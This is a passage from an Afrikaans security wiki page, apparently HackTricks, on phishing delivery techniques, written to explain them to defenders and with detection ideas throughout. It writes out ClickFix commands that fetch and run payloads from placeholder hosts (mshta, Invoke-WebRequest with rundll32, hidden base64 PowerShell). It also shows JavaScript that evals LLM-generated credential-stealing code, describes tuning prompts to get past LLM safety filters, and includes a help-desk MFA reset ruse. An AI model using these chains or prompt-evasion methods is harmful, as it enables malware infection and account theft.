- Die TDS kan toegang beheer op grond van die referrer, toegangsdomein, geografiese ligging, blaaier-/toestelvingerafdruk, VPN-/datasentrumkontroles, klikkonteks en tellers per sessie, wat dit vir ontleders onmoontlik maak om herhalings met voorspelbare resultate uit te voer.

Idees vir verdedigers:
- Vergelyk die **vertoonde** `href` met die **werklike** navigasieteiken wat tydens die klik gegenereer word.
- Soek na `document.addEventListener(..., true)`-hanteerders wat sowel `preventDefault()` as `stopImmediatePropagation()` aanroep in verband met `window.open`, `about:blank` of gesimuleerde klikke op ankerskakels.
- Beskou groepe nuutgeregistreerde sagteware-aflaaidomeine wat almal dieselfde CloudFront/JS-stadium laai, as ’n sterk aanduiding van ’n SEO-poisoning/TDS-patroon.

### <span class="translation-source-anchor" id="clickfix-from-fake-verification-pages--archive-looking-lolbas-fetches"></span>ClickFix vanaf vals verifikasiebladsye + argiefagtige LOLBAS-afhaalaksies
Sommige TDS-vertakkings eindig op ’n vals verifikasiebladsy (in Cloudflare/IUAM-styl) wat die slagoffer aansê om ’n vertroude Windows-binêre lêer uit te voer, soos:<sup>[[9]](#references)</sup>

```cmd
C:\Windows\SysWOW64\mshta.exe https://example[.]com/navy.7z
```

Notas:
- `mshta.exe` voer die **HTA/VBScript aan die begin van die respons** uit, selfs al gee die URL voor dat dit ’n `.7z`-argief is; aangehegte argiefdata kan bloot ’n afleidingsmanoeuvre wees.
- Opvolgstadia gee dikwels steeds ’n verkeerde lêertipe voor (`.rtf` vir PowerShell, `.asar` vir Python, ZIP-lêers met opgevulde binêre lêers) en skakel dan oor na **handmatige PE-kartering / uitvoering in die geheue**.
- As jy op een van hierdie kettings reageer, bewaar **netwerkdata + geheue vanaf die eerste suksesvolle uitvoering**: latere heruitvoerings wys dalk net ’n onskadelike installeerder/SFX-pad of misluk omdat die vrystelling van die payload/sleutel aan die oorspronklike TDS-sessie gekoppel was.

### <span class="translation-source-anchor" id="clickfix-dll-afleweringstaktiek-vals-cert-opdatering"></span><span class="translation-source-anchor" id="clickfix-dll-delivery-tradecraft-fake-cert-update"></span>ClickFix-DLL-afleweringstegnieke (vals CERT-opdatering)
* Lokmiddel: ’n gekloonde nasionale CERT-advies met ’n **Werk by**-knoppie wat stapsgewyse instruksies vir ’n “regstelling” vertoon. Slagoffers word aangesê om ’n batch-lêer uit te voer wat ’n DLL aflaai en dit via `rundll32`.<sup>[[12]](#references)</sup> uitvoer.
* Tipiese waargenome batch-ketting:
  ```cmd
  echo powershell -Command "Invoke-WebRequest -Uri 'https://example[.]org/notepad2.dll' -OutFile '%TEMP%\notepad2.dll'"
  echo timeout /t 10
  echo rundll32.exe "%TEMP%\notepad2.dll",notepad
  ```
  * `Invoke-WebRequest` plaas die payload in `%TEMP%`, ’n kort slaaptyd verberg netwerk-jitter, en dan roep `rundll32` die geëksporteerde intreepunt aan (`notepad`).
* Die DLL stuur die gasheer se identiteit as ’n baken en peil C2 elke paar minute. Afgeleë taakopdragte kom aan as **base64-gekodeerde PowerShell** wat verborge en met beleidsomseiling uitgevoer word:
  ```powershell
  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * Dit behou C2-buigsaamheid (die bediener kan take omruil sonder om die DLL op te dateer) en verberg konsolevensters. Soek na PowerShell-kinderprosesse van `rundll32.exe` deur `-WindowStyle Hidden` + `FromBase64String` + `Invoke-Expression` saam te gebruik.
* Verdedigers kan soek na HTTP(S)-terugverbindings in die vorm `...page.php?tynor=<COMPUTER>sss<USER>` en peilintervalle van 5 minute nadat die DLL gelaai is.

---

## <span class="translation-source-anchor" id="vertoongeaktiveerde-malvertising-deur-rtb"></span><span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>Advertensies met kwaadwillige inhoud wat deur vertoning geaktiveer word via RTB

Anders as ’n geborgde soekresultaat wat ’n klik vereis, kan ’n RTB-advertensie derdeparty-JavaScript laai wanneer die advertensie-inhoud daarvan op ’n webwerf of in ’n toepassing vertoon word. Citizen Lab het advertensie-etikette waargeneem wat ’n afsonderlike besluitbediener met advertensie-identifiseerders gekontak het. Die meeste advertensievertonings het ’n leë antwoord ontvang; gekose vertonings kon JavaScript ontvang. ’n Onskadelike antwoord tydens herhaling bewys dus nie dat elke kyker dieselfde inhoud ontvang het nie.<sup>[[14]](#references)</sup>

Dit is ’n **afleweringsmeganisme**, nie op sigself ’n uitbuiting nie: die uitvoering van JavaScript in ’n konteks waar advertensies vertoon word, installeer nie outomaties spioenasiesagteware nie. Die onderliggende blaaier- of bedryfstelseluitbuiting is nie bekend gemaak nie, dus is ’n advertensievertoning of versoek aan die besluitbediener alleen nie bewys van infeksie nie. Vir die koppeling van identifiseerders by RTB-teikenstelling, sien [Bedreigingsmodellering en identiteitsskeiding](../../privacy/threat-modeling-and-identity-separation.md).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="uitvissingbedrywighede-versterk-met-ai"></span><span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>KI-verbeterde phishing-bedrywighede
Aanvallers skakel nou **LLM- en stemklonings-API’s** aan mekaar vir volledig gepersonaliseerde lokboodskappe en intydse interaksie.

| Laag | Voorbeeld van gebruik deur ’n bedreigingsakteur |
|-------|-----------------------------|
|Outomatisering|Genereer en stuur >100 k e-posse / SMS’e met ewekansig gevarieerde bewoording en opsporingskakels.|
|Generatiewe KI|Skep *eenmalige* e-posse wat na openbare samesmeltings en verkrygings en binnegrappies van sosiale media verwys; gebruik ’n vervalste uitvoerende hoof se stem in ’n terugbelbedrogspul.|
|Agentiese KI|Registreer outonoom domeine, versamel oopbron-inligting en stel opvolg-e-posse saam wanneer ’n slagoffer klik maar nie aanmeldbesonderhede indien nie.|

**Verdediging:**  
• Voeg **dinamiese baniere** by wat boodskappe uitlig wat deur onvertroude outomatisering gestuur is (deur middel van ARC/DKIM-afwykings).  
• Gebruik **stembiometriese verifikasiefrases** vir hoërisiko-telefoniese versoeke.  
• Simuleer voortdurend KI-gegenereerde lokboodskappe in bewusmakingsprogramme – statiese sjablone is verouderd.

Sien ook – misbruik van agentiese blaaiery vir phishing van aanmeldbesonderhede:

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

Sien ook – KI-agentmisbruik van plaaslike CLI-nutsmiddels en MCP (vir ’n inventaris van geheime en opsporing):

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-ondersteunde-samestelling-van-uitvissing-javascript-tydens-looptyd-kodegenerering-in-die-blaaier"></span><span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLM-gesteunde samestelling van phishing-JavaScript tydens uitvoering (kodegenerering in die blaaier)

Aanvallers kan HTML versprei wat onskadelik lyk en **die inligtingsteller tydens uitvoering genereer** deur ’n **vertroude LLM-API** vir JavaScript te vra en dit dan in die blaaier uit te voer (bv. `eval` of dinamiese `<script>`).<sup>[[8]](#references)</sup>

1. **Prompt as verdoeseling:** enkodeer eksfiltrasie-URL’s/Base64-stringe in die prompt; pas die bewoording herhaaldelik aan om veiligheidsfilters te omseil en hallusinasies te verminder.
2. **Kliëntkant-API-oproep:** wanneer dit laai, roep JS ’n openbare LLM (Gemini/DeepSeek/ens.) of ’n CDN-instaanbediener aan; slegs die prompt/API-oproep is in die statiese HTML teenwoordig.
3. **Stel saam en voer uit:** voeg die antwoord saam en voer dit uit (polimorf per besoek):

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **Phishing/eksfiltrasie:** die gegenereerde kode verpersoonlik die lokmiddel (bv. LogoKit-tokenontleding) en stuur aanmeldbesonderhede na die eindpunt wat in die prompt versteek is.

**Ontduikingseienskappe**
- Verkeer gaan na bekende LLM-domeine of betroubare CDN-instaanbedieners; soms via WebSockets na ’n backend.
- Geen statiese payload nie; kwaadwillige JS bestaan eers ná weergawe.
- Nie-deterministiese generering lewer **unieke** aanmeldbesonderhedediewe vir elke sessie.

**Opsporingsidees**
- Laat sandboxes loop met JS geaktiveer; merk **looptyd-`eval`/dinamiese skripskepping waarvan die bron LLM-antwoorde is**.
- Soek na POST-versoeke vanaf die front-end na LLM-API’s wat onmiddellik gevolg word deur `eval`/`Function` op die teruggestuurde teks.
- Stel waarskuwings in vir ongemagtigde LLM-domeine in kliëntverkeer, gevolg deur POST-versoeke wat aanmeldbesonderhede stuur.

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA-moegheid / Push-bombardering-variant – Gedwonge terugstelling
Benewens klassieke push-bombardering **dwing operateurs eenvoudig ’n nuwe MFA-registrasie af** tydens die oproep na die hulpdiens, wat die gebruiker se bestaande token ongeldig maak.  Enige daaropvolgende aanmeldversoek lyk vir die slagoffer wettig.

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

Monitor AzureAD/AWS/Okta-gebeure waar **`deleteMFA` + `addMFA`** **binne minute vanaf dieselfde IP** plaasvind.



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>Klembordkaping / Pastejacking

Aanvallers kan kwaadwillige opdragte ongemerk vanaf ’n gekompromitteerde webblad of ’n webblad met ’n misleidend soortgelyke domeinnaam na die slagoffer se klembord kopieer en die gebruiker dan mislei om dit binne **Win + R**, **Win + X** of ’n terminaalvenster te plak, wat arbitrêre kode uitvoer sonder enige aflaai of aanhangsel.


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobiele uitvissing en verspreiding van kwaadwillige toepassings (Android en iOS)


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-toestelkoppelingskaping-via-qr-social-engineering"></span><span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>WhatsApp-toestelkoppeling gekaap deur sosiale manipulering met ’n QR-kode
* ’n Lokbladsy (bv. ’n vals ministerie- of CERT-“kanaal”) vertoon ’n WhatsApp Web/Desktop-QR-kode en gee die slagoffer opdrag om dit te skandeer, wat die aanvaller ongemerk as ’n **gekoppelde toestel** byvoeg.<sup>[[12]](#references)</sup>
* Die aanvaller kry onmiddellik toegang tot kletse en kontakte totdat die sessie verwyder word. Slagoffers kan later ’n kennisgewing sien dat ’n “nuwe toestel gekoppel” is; verdedigers kan soek na onverwagte toestelkoppelingsgebeure kort ná besoeke aan onvertroude bladsye met QR-kodes.

### <span class="translation-source-anchor" id="mobielbeperkte-phishing-om-crawlerssandboxes-te-ontduik"></span><span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>Uitvissing wat tot mobiele toestelle beperk is om kruipers en sandkaste te ontduik
Operateurs beperk hul uitvissingsprosesse toenemend met ’n eenvoudige toestelkontrole sodat rekenaarkruipers nooit die finale bladsye bereik nie. ’n Algemene patroon is ’n klein skrip wat toets of die DOM aanraking ondersteun en die resultaat na ’n bedienereindpunt stuur; nie-mobiele kliënte ontvang HTTP 500 (of ’n leë bladsy), terwyl mobiele gebruikers die volledige proses te sien kry.<sup>[[7]](#references)</sup>

Minimale kliëntkodefragment (tipiese logika):

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js`-logika (vereenvoudig):

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

Bedienergedrag wat dikwels waargeneem word:
- Stel ’n sessiekoekie tydens die eerste laai.
- Aanvaar `POST /detect {"is_mobile":true|false}`.
- Gee 500 (of ’n plekhouer) terug vir daaropvolgende GET-versoeke wanneer `is_mobile=false`; lewer die phishing-inhoud slegs as `true`.

Heuristieke vir opsporing en identifisering:
- urlscan-navraag: `filename:"detect_device.js" AND page.status:500`
- Webtelemetrie: opeenvolging van `GET /static/detect_device.js` → `POST /detect` → HTTP 500 vir nie-mobiele toestelle; versoeke van werklike slagoffers op mobiele toestelle gee 200 terug, gevolg deur HTML/JS.
- Blokkeer of ondersoek bladsye wat inhoud uitsluitlik van `ontouchstart` of soortgelyke toestelkontroles afhanklik maak.

Wenke vir verdediging:
- Laat crawlers loop met vingerafdrukke wat soos dié van mobiele toestelle lyk en met JS geaktiveer, sodat inhoud wat agter ’n toegangskontrole is, sigbaar word.
- Stel waarskuwings in vir verdagte 500-antwoorde wat volg op `POST /detect` op pas geregistreerde domeine.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Die skep van domeinvariante wat in phishing gebruik word (Zeltser)](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [Die opsporing van phishing: gereedskap en tegnieke (0xPatrik)](https://0xpatrik.com/phishing-domains/)
- [3] [Steel aanmeldbewyse en omseil 2FA met noVNC (mr.d0x)](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [Steel sessies en omseil 2FA met EvilnoVNC (darkbyte.net)](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Hoe om DKIM met Postfix op Debian Wheezy te installeer en op te stel (DigitalOcean)](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025 Unit 42 se wêreldwye verslag oor insidentreaksie – uitgawe oor sosiale manipulasie](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [Stille smishing – phishing-infrastruktuur met toegangskontrole vir mobiele toestelle en opsporingsheuristieke (Sekoia.io)](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [Die volgende grens van aanvalle met samestelling tydens uitvoering: die gebruik van LLMs om phishing-JavaScript intyds te genereer](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [Nabootsing, klikkaping en TDS: binne ’n ekosisteem vir die verspreiding van wanware](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Bitsquatting van Windows.com (Remy Hax)](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [Kaping van verkeer na Microsoft se windows.com deur bisse om te keer (BleepingComputer)](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [Liefde? Eintlik: ’n vals afspraaktoepassing as lokmiddel in ’n geteikende spioenasiewareveldtog in Pakistan](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChat se IoCs en voorbeelde](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFection blootgelê: hoe Discover-Tech geteikende advertensies in ’n kanaal vir zero-click-spioenasieware van huurlinge omskep het](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)

{{#include ../../banners/hacktricks-training.md}}
